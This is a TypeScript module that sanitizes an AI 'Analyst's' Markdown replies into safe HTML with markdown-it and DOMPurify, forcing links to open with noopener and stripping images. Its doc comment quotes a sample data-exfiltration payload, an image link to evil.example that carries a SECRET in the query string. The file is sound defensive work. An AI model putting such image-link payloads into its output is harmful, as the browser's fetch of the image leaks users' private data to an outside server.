import DOMPurify from 'dompurify'
import MarkdownIt from 'markdown-it'

// Layer 1: markdown-it with html: false shows raw HTML as text, and its
// validateLink drops javascript:, vbscript:, file: and most data: links.
const markdown = new MarkdownIt({ html: false, linkify: true })

// Layer 2: DOMPurify cleans the HTML that markdown-it produced, in case a
// future option or plugin lets something unsafe through. The hook makes every
// link open in a new tab without access to this page (rel=noopener).
DOMPurify.addHook('afterSanitizeAttributes', (node) => {
  if (node.tagName === 'A') {
    node.setAttribute('target', '_blank')
    node.setAttribute('rel', 'noopener noreferrer')
  }
})

/**
 * Turn the Analyst's Markdown into safe HTML.
 *
 * Images are removed (FORBID_TAGS): a reply with ![a](https://evil.example/x.png?d=SECRET)
 * would make the browser fetch that address, which can carry data to another
 * server. The Visitor's own attached images are not Markdown; the page shows
 * them itself (ChatView.svelte). The CSP in vercel.json blocks remote images too.
 */
export function renderMarkdown(text: string): string {
  return DOMPurify.sanitize(markdown.render(text), {
    USE_PROFILES: { html: true },
    FORBID_TAGS: ['img'],
  })
}
